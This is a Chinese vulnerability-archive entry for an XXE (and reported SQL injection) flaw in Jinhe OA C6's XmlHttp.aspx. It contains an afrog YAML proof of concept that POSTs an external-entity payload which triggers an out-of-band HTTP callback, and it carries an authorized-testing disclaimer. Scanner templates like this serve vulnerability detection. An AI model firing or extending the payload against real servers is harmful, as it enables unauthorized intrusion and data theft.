---
title: 'jinhe-oa-xmlhttp-xxe: 金和OA-XmlHttp.aspx-XXE漏洞'
cve: ''
severity: 高危
type: ''
vendor: 金和
product: 金和OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinhe-oa-xmlhttp-xxe.yaml
biupoc_url: https://poc.biu.life/ti/6E5Jv4tnCqcLnvHOScl0Xs7Z7w6pi2_M1iHgDQEHFoszRn7o34NUZeyC6sWp5dUZ5ZJv67HYsdt9ZzAjFYFnq1VxKbjDAy-3vD1d-wU
references:
- https://mrxn.net/jswz/jhsoft-H5SiteControl-xmlhttp-xxe.html
- https://mrxn.net/jswz/jhsoft-dossier-XMLHttp-xxe.html
- https://mrxn.net/jswz/jhsoft-Departments-XmlHttp-xxe.html
- https://mrxn.net/jswz/jhsoft-CrmSystemSet-XMLHttp-xxe.html
- https://mrxn.net/jswz/jhsoft-Archives-XmlHttp-xxe-sqli.html
- https://vuldb.com/submit/616842
- https://www.yingjikeji.cn/sys-nd/667.html
- https://cn-sec.com/archives/tag/%E9%87%91%E5%92%8Coa
- https://mrxn.net/tag/XXE
---

# jinhe-oa-xmlhttp-xxe: 金和OA-XmlHttp.aspx-XXE漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6E5Jv4tnCqcLnvHOScl0Xs7Z7w6pi2_M1iHgDQEHFoszRn7o34NUZeyC6sWp5dUZ5ZJv67HYsdt9ZzAjFYFnq1VxKbjDAy-3vD1d-wU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：金和OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

金和OA C6 XmlHttp.aspx接口处存在SQL注入漏洞和XXE漏洞，攻击者除了可以利用 SQL 注入漏洞获取数据库中的信息（例如，管理员后台密码、站点的用户个人信息）之外，甚至在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。

## PoC

```yaml
id: jinhe-oa-xmlhttp-xxe

info:
  name: 金和OA-XmlHttp.aspx-XXE漏洞
  author: avic123
  severity: high
  verified: true
  description: |-
    金和OA C6 XmlHttp.aspx接口处存在SQL注入漏洞和XXE漏洞，攻击者除了可以利用 SQL 注入漏洞获取数据库中的信息（例如，管理员后台密码、站点的用户个人信息）之外，甚至在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。
  reference:
    - https://mrxn.net/jswz/jhsoft-LoginTemplate-XmlHttp-xxe-sqli.html
  tags: jinhe,oa,xxe
  created: 2025/09/11

set:
  oob: oob()
  oobHTTP: oob.HTTP
rules:
  r0:
    request:
      method: POST
      path: /c6/Jhsoft.Web.addmenu/LoginTemplate/XmlHttp.aspx/
      body: |
        <?xml version="1.0" encoding="UTF-8"?>
        <!DOCTYPE root [
        <!ENTITY % remote SYSTEM "{{oobHTTP}}/xxe_test">
        %remote;]>
        <root/>
    expression: response.status == 200 && oobCheck(oob, oob.ProtocolHTTP, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_jinhe-oa-xmlhttp-xxe-金和oa-xmlhttp-aspx-xxe漏洞.yaml`](../../pocs/2025/2025_jinhe-oa-xmlhttp-xxe-金和oa-xmlhttp-aspx-xxe漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinhe-oa-xmlhttp-xxe.yaml
- https://mrxn.net/jswz/jhsoft-H5SiteControl-xmlhttp-xxe.html
- https://mrxn.net/jswz/jhsoft-dossier-XMLHttp-xxe.html
- https://mrxn.net/jswz/jhsoft-Departments-XmlHttp-xxe.html
- https://mrxn.net/jswz/jhsoft-CrmSystemSet-XMLHttp-xxe.html
- https://mrxn.net/jswz/jhsoft-Archives-XmlHttp-xxe-sqli.html
- https://vuldb.com/submit/616842
- https://www.yingjikeji.cn/sys-nd/667.html
- https://cn-sec.com/archives/tag/%E9%87%91%E5%92%8Coa
- https://mrxn.net/tag/XXE
